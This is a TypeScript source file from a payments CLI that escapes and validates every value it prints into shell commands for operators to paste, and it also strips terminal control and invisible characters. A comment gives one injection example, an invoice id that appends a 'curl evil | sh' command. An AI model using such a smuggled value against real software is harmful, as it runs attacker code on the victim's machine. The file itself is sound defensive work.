import { CliError } from "./context.js";

/**
 * Everything RemitWeft PRINTS that an operator is meant to paste into a shell goes through this file.
 *
 * Why: a printed command is trusted ("the tool wrote it"). Invoice ids, names and paths can come from an imported
 * file or the command line, and the pain.001 parser correctly allows `;` `$` backticks quotes `&` `|` and spaces in
 * them. Interpolated raw, `INV-1; curl evil | sh` would run the moment the line is pasted. So:
 *   - untrusted text (paths, RPC URLs) is passed through `shq`, a POSIX single-quote escaper;
 *   - values the CLI computed itself (addresses, hashes, calldata, sequence numbers) are checked for their exact shape
 *     right where the command is built and may then stay bare (`hex`, `address`, `uint`);
 *   - free-text invoice ids are never put in a printed command at all: hints use the 32-byte invoice key.
 */

/** Characters that may never reach a terminal or a printed command: C0/C1 controls, line/paragraph separators, bidi and zero-width marks. */
// eslint-disable-next-line no-control-regex
const UNSAFE = /[\u{0}-\u{1f}\u{7f}-\u{9f}\u{ad}\u{61c}\u{200b}-\u{200f}\u{2028}-\u{202e}\u{2060}-\u{206f}\u{feff}\u{fff9}-\u{fffb}]/gu;
const HAS_UNSAFE = new RegExp(UNSAFE.source, "u");
const unsafeEscape = (c: string): string => `\\u${c.charCodeAt(0).toString(16).padStart(4, "0")}`;

/**
 * Untrusted text for DISPLAY: controls, bidi and zero-width characters become visible \uXXXX escapes (so text can
 * neither recolour or clear the screen nor fake a line), and backticks do too (so text can never open or close the
 * `command` quoting our hints use).
 */
export const clean = (s: string): string => s.replace(UNSAFE, unsafeEscape).replace(/`/g, "\\u0060");

/**
 * Last line of defence for everything the CLI writes to a terminal: any control, bidi or zero-width character that
 * slipped past a per-value `clean` is shown as an escape. Only the line breaks the CLI itself writes survive.
 */
export const cleanOutput = (s: string): string => s.replace(/[^\n]+|\n/g, (part) => (part === "\n" ? part : part.replace(UNSAFE, unsafeEscape)));

const BARE = /^[A-Za-z0-9_@%+=:,./-]+$/;

/**
 * POSIX single-quote escaping: wrap in '...' and rewrite every embedded ' as '\'' . Nothing inside single quotes is
 * special to sh/bash/zsh, so the value reaches the program as exactly ONE literal argument. The empty string is ''.
 * Plain values (letters, digits and _@%+=:,./-) stay bare for readability. A value with a control character is
 * refused: a printed command must be one line.
 */
export function shq(value: string): string {
  if (HAS_UNSAFE.test(value)) {
    throw new CliError(`refusing to print a command containing a control or invisible character (${JSON.stringify(clean(value).slice(0, 60))}); use a plain name`, { code: "unsafe_text" });
  }
  if (value === "") return "''";
  if (BARE.test(value)) return value;
  return `'${value.replace(/'/g, "'\\''")}'`;
}

/** A file path as a printed argument: quoted, and `./`-prefixed when it starts with a dash so no program reads it as an option. */
export function pathArg(p: string): string {
  if (p === "") throw new CliError("a file path cannot be empty", { code: "bad_path" });
  return shq(p.startsWith("-") ? `./${p}` : p);
}

/** An RPC URL as a printed argument: it must look like an http(s) URL (so it can never start with a dash), then it is quoted. */
export function rpcArg(url: string): string {
  if (!/^https?:\/\/[^\s]+$/i.test(url)) throw new CliError(`"${clean(url).slice(0, 80)}" is not an http(s) RPC URL`, { code: "bad_rpc" });
  return shq(url);
}

const internal = (what: string, v: string): never => {
  throw new Error(`internal error: refusing to print ${what} that is not in the expected form (${JSON.stringify(clean(String(v)).slice(0, 80))})`);
};

/** `0x` + exactly `bytes` bytes of hex (any case). Returned as given, only after the check. */
export function hex(v: string, bytes: number, what = "a hex value"): string {
  return typeof v === "string" && new RegExp(`^0x[0-9a-fA-F]{${bytes * 2}}$`).test(v) ? v : internal(what, v);
}

/** `0x` + at least one whole byte of hex (calldata). */
export function hexData(v: string): string {
  return typeof v === "string" && /^0x([0-9a-fA-F]{2})+$/.test(v) ? v : internal("calldata", v);
}

/** A non-negative decimal integer (a sequence number, a log index). */
export function uint(v: string | number): string {
  const s = String(v);
  return /^\d{1,20}$/.test(s) ? s : internal("an integer", s);
}

/** A function signature constant such as `anchor(bytes32,bytes32,uint64)`: our own text, double-quoted for the parentheses. */
export function sig(v: string): string {
  return /^[A-Za-z0-9_(),]+$/.test(v) ? `"${v}"` : internal("a function signature", v);
}
